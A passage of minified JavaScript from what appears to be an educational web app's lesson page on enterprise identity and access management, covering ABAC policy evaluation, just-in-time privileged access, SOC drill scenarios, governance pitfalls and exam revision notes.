border-slate-800",children:[e.jsx("button",{onClick:()=>b("10.14.20.105"),className:s("p-2 rounded-lg text-[11px] font-bold border transition-all text-center",r.startsWith("10.14.")?"bg-indigo-950 text-indigo-300 border-indigo-700":"bg-slate-900 text-slate-400 border-slate-800"),children:"Office Intranet (10.14.20.105)"}),e.jsx("button",{onClick:()=>b("203.115.42.88"),className:s("p-2 rounded-lg text-[11px] font-bold border transition-all text-center",r.startsWith("10.14.")?"bg-slate-900 text-slate-400 border-slate-800":"bg-rose-950 text-rose-300 border-rose-700"),children:"External Public IP (203.115.42.88)"})]})]}),e.jsxs("div",{className:"bg-slate-950 p-5 rounded-xl border border-slate-800 space-y-3 flex flex-col justify-between text-xs",children:[e.jsxs("div",{className:"space-y-3",children:[e.jsx("span",{className:"text-xs font-bold text-slate-400 uppercase tracking-wider block",children:"Policy Decision Point (PDP) Evaluation"}),e.jsx("p",{className:"text-xs md:text-sm text-slate-200 leading-relaxed bg-slate-900 p-4 rounded-lg border border-slate-800",children:A.reason})]}),e.jsx("div",{className:"p-3 bg-slate-900/60 rounded-lg border border-slate-800 text-[11px] text-slate-400 space-y-1",children:e.jsxs("div",{children:[e.jsx("strong",{children:"XACML PDP Rule Architecture: "})," Evaluates dynamic predicates across Subject + Resource + Action + Environment dimensions simultaneously."]})})]})]})]}),e.jsxs("section",{className:"bg-slate-900/90 border border-slate-800 rounded-2xl p-6 space-y-6 shadow-xl",children:[e.jsxs("div",{className:"flex items-center justify-between flex-wrap gap-4 border-b border-slate-800 pb-4",children:[e.jsxs("div",{children:[e.jsxs("h2",{className:"text-lg md:text-xl font-bold text-white flex items-center gap-2",children:[e.jsx("span",{children:"🛡️"})," Studio 2: Privileged Access Management (PAM) Just-In-Time (JIT) Sandbox"]}),e.jsx("p",{className:"text-xs text-slate-400",children:"Experience Zero Standing Privileges (ZSP): request temporary root access tied to a change ticket with dual-custody review."})]}),e.jsx("div",{className:s("px-3 py-1 rounded-full text-xs font-bold border",d.badgeColor),children:d.status})]}),e.jsxs("div",{className:"grid grid-cols-1 md:grid-cols-2 gap-6",children:[e.jsxs("div",{className:"bg-slate-950 p-5 rounded-xl border border-slate-800 space-y-4 text-xs",children:[e.jsx("span",{className:"font-bold text-slate-400 uppercase tracking-wider block",children:"JIT Elevation Request Parameters"}),e.jsxs("label",{className:"flex items-center justify-between p-3 bg-slate-900 rounded-lg border border-slate-800 cursor-pointer",children:[e.jsxs("div",{children:[e.jsx("div",{className:"font-semibold text-white",children:"Dual-Custody Supervisor Approval (Checker)"}),e.jsx("div",{className:"text-[10px] text-slate-400",children:"Senior SecOps Architect formally signed change ticket"})]}),e.jsx("input",{type:"checkbox",checked:n,onChange:o=>g(o.target.checked),className:"accent-indigo-500 w-4 h-4"})]}),e.jsxs("div",{className:"space-y-1.5",children:[e.jsx("span",{className:"text-slate-300 font-semibold block",children:"Ephemeral Elevation Duration:"}),e.jsxs("div",{className:"flex gap-2",children:[e.jsx("button",{onClick:()=>l(30),className:s("px-3 py-1.5 rounded-lg text-xs font-bold transition-all",u===30?"bg-indigo-600 text-white":"bg-slate-900 text-slate-400 border border-slate-800"),children:"30 Minutes (Standard Patch)"}),e.jsx("button",{onClick:()=>l(60),className:s("px-3 py-1.5 rounded-lg text-xs font-bold transition-all",u===60?"bg-indigo-600 text-white":"bg-slate-900 text-slate-400 border border-slate-800"),children:"60 Minutes (Emergency DB Re-index)"})]})]})]}),e.jsxs("div",{className:"bg-slate-950 p-5 rounded-xl border border-slate-800 space-y-3 flex flex-col justify-between text-xs",children:[e.jsxs("div",{className:"space-y-2",children:[e.jsx("span",{className:"text-xs font-bold text-slate-400 uppercase tracking-wider block",children:"PAM Security Governance State"}),e.jsx("p",{className:"text-xs md:text-sm text-slate-200 leading-relaxed bg-slate-900 p-4 rounded-lg border border-slate-800",children:d.desc})]}),e.jsxs("div",{className:"p-3 bg-slate-900/60 rounded-lg border border-slate-800 text-[11px] text-slate-400",children:[e.jsx("strong",{children:"ZSP Compliance: "})," Privileges expire automatically when the timer reaches zero. Passwords rotate in CyberArk vault upon session closure."]})]})]})]}),e.jsxs("section",{className:"bg-slate-900/90 border border-slate-800 rounded-2xl p-6 space-y-6 shadow-xl",children:[e.jsxs("div",{className:"flex items-center justify-between flex-wrap gap-4 border-b border-slate-800 pb-4",children:[e.jsxs("div",{children:[e.jsxs("h2",{className:"text-lg md:text-xl font-bold text-white flex items-center gap-2",children:[e.jsx("span",{children:"🏛️"})," Studio 3: Regional SOC Incident Response Drills (West Bengal)"]}),e.jsx("p",{className:"text-xs text-slate-400",children:"Real-world enterprise IAM overhauls, PAM migrations, and PAW deployments across state infrastructure."})]}),e.jsx("div",{className:"flex flex-wrap gap-2",children:Object.keys(S).map(o=>e.jsx("button",{onClick:()=>T(o),className:s("px-3 py-1.5 rounded-lg text-xs font-bold transition-all duration-200",h===o?"bg-indigo-600 text-white shadow-lg shadow-indigo-950":"bg-slate-950 text-slate-400 hover:text-white border border-slate-800"),children:o==="barrackpore_iam_overhaul"?"Barrackpore IAM":o==="kolkata_fintech_pam"?"Kolkata PAM ZSP":"Ichapur PAW Deployment"},o))})]}),e.jsxs("div",{className:"bg-slate-950 p-6 rounded-xl border border-slate-800 space-y-4",children:[e.jsxs("div",{className:"flex items-center justify-between border-b border-slate-800 pb-3",children:[e.jsx("span",{className:"text-base font-bold text-white",children:x.title}),e.jsx("span",{className:"text-xs text-indigo-400 font-mono bg-indigo-950 px-3 py-1 rounded-full border border-indigo-800",children:x.location})]}),e.jsxs("div",{className:"text-xs text-slate-400",children:[e.jsx("strong",{className:"text-slate-300",children:"Lead SecOps Engineers: "})," ",x.engineers]}),e.jsxs("div",{className:"grid grid-cols-1 md:grid-cols-3 gap-4 text-xs",children:[e.jsxs("div",{className:"bg-slate-900 p-4 rounded-lg border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-bold text-rose-400 uppercase text-[10px] tracking-wider block",children:"Operational Vulnerability"}),e.jsx("p",{className:"text-slate-300 leading-relaxed",children:x.threatScenario})]}),e.jsxs("div",{className:"bg-slate-900 p-4 rounded-lg border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-bold text-indigo-400 uppercase text-[10px] tracking-wider block",children:"Enterprise IAM Architecture"}),e.jsx("p",{className:"text-slate-300 leading-relaxed",children:x.solution})]}),e.jsxs("div",{className:"bg-slate-900 p-4 rounded-lg border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-bold text-emerald-400 uppercase text-[10px] tracking-wider block",children:"Auditable Outcome"}),e.jsx("p",{className:"text-slate-300 leading-relaxed",children:x.outcome})]})]})]})]}),e.jsxs("section",{className:"grid grid-cols-1 md:grid-cols-2 gap-6",children:[e.jsxs("div",{className:"bg-rose-950/20 border border-rose-900/40 rounded-2xl p-6 space-y-4",children:[e.jsxs("h3",{className:"text-base font-bold text-rose-400 flex items-center gap-2",children:[e.jsx("span",{children:"⚠️"})," Common IAM Governance Pitfalls"]}),e.jsxs("ul",{className:"space-y-3 text-xs text-slate-300",children:[e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-rose-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Neglecting the 'Mover' in JML Lifecycle:"})," Adding new department roles without revoking old permissions creates dangerous Privilege Creep."]})]}),e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-rose-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Allowing Permanent Standing Admin Accounts:"})," Static root/domain admin passwords are primary targets for lateral movement and ransomware."]})]}),e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-rose-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Ignoring Machine Identities:"})," Hardcoding API keys and database passwords into microservice config files leaks secrets to Github."]})]})]})]}),e.jsxs("div",{className:"bg-emerald-950/20 border border-emerald-900/40 rounded-2xl p-6 space-y-4",children:[e.jsxs("h3",{className:"text-base font-bold text-emerald-400 flex items-center gap-2",children:[e.jsx("span",{children:"🛡️"})," Enterprise IAM Best Practices"]}),e.jsxs("ul",{className:"space-y-3 text-xs text-slate-300",children:[e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-emerald-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Enforce Zero Standing Privileges (ZSP):"})," Grant admin rights only Just-In-Time (JIT) with mandatory dual-custody approval."]})]}),e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-emerald-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Automate JML via SCIM 2.0:"})," Instantly de-provision all SaaS and on-prem access within 30 seconds of employee termination."]})]}),e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-emerald-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Implement Contextual ABAC & Maker-Checker:"})," Restrict high-value transactions to trusted subnets and enforce dual-authorization."]})]})]})]})]}),e.jsxs("section",{className:"bg-slate-900/90 border border-slate-800 rounded-2xl p-6 space-y-4 shadow-xl",children:[e.jsxs("div",{className:"flex items-center gap-2 text-indigo-400 font-bold text-base border-b border-slate-800 pb-3",children:[e.jsx("span",{children:"💡"})," Instructor Hints & Retention Checklist"]}),e.jsxs("div",{className:"grid grid-cols-1 md:grid-cols-2 gap-4 text-xs text-slate-300",children:[e.jsxs("div",{className:"bg-slate-950 p-4 rounded-xl border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-bold text-indigo-300",children:"Think About:"}),e.jsx("p",{className:"leading-relaxed",children:"Why does modern PAM eliminate static root passwords entirely? Because engineers check out temporary short-lived SSH certificates, meaning nobody knows the underlying root password and there is nothing to steal!"})]}),e.jsxs("div",{className:"bg-slate-950 p-4 rounded-xl border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-bold text-emerald-300",children:"Student Checklist:"}),e.jsxs("ul",{className:"space-y-1.5 list-disc list-inside text-slate-400",children:[e.jsx("li",{children:"ABAC evaluates Subject, Resource, Action, and Environment at runtime."}),e.jsx("li",{children:"Zero Standing Privileges (ZSP) grants admin rights only Just-In-Time (JIT)."}),e.jsx("li",{children:"JML lifecycle automation via SCIM 2.0 eliminates orphan accounts."}),e.jsx("li",{children:"Separation of Duties (SoD) enforces Maker-Checker dual authorization."}),e.jsx("li",{children:"Privileged Access Workstations (PAWs) isolate admin logins from web malware."})]})]})]})]}),e.jsxs("section",{className:"space-y-4",children:[e.jsxs("div",{className:"flex items-center gap-3",children:[e.jsx("div",{className:"p-2 rounded-lg bg-indigo-950 border border-indigo-800 text-indigo-400 text-lg",children:"🐍"}),e.jsxs("div",{children:[e.jsx("h2",{className:"text-xl font-bold text-white",children:"Hands-on Enterprise IAM Governance Lab Script"}),e.jsx("p",{className:"text-xs text-slate-400",children:"Standalone Python script simulating ABAC policy decisions, PAM JIT elevation, and Separation of Duties (SoD) toxic combination detection"})]})]}),e.jsx(E,{fileModule:D,title:"iam_governance_engine.py",highlightLines:[25,45,65,85,105]})]}),e.jsx("section",{className:"space-y-4",children:e.jsx(I,{title:"Enterprise IAM & Governance FAQs",questions:N})}),e.jsx(C,{note:"For your BCA BCAC703 examination: Master the 4 pillars of enterprise IAM (Authentication, Authorization, IGA Governance, and PAM). Differentiate between RBAC and ABAC across Subject, Resource, Action, and Environment dimensions. Explain the Joiner-Mover-Leaver (JML) lifecycle and how SCIM 2.0 prevents Orphan Accounts and Privilege Creep. Detail the architecture of Zero Standing Privileges (ZSP), Just-In-Time (JIT) elevation, and Separation of Duties (SoD) Maker-Checker workflows."}),e.jsx("section",{className:"space-y-4",children:e.jsx(w,{content:j,title:"Topic 11: Enterprise IAM & Governance Study Guide",stampEnabled:!0,showDownload:!0,downloadButtonText:"Download Topic 11 Note",downloadFileName:"topic11_enterprise_iam_note.txt"})})]})})},F=Object.freeze(Object.defineProperty({__proto__:null,default:M},Symbol.toStringTag,{value:"Module"}));export{W as T,F as a};
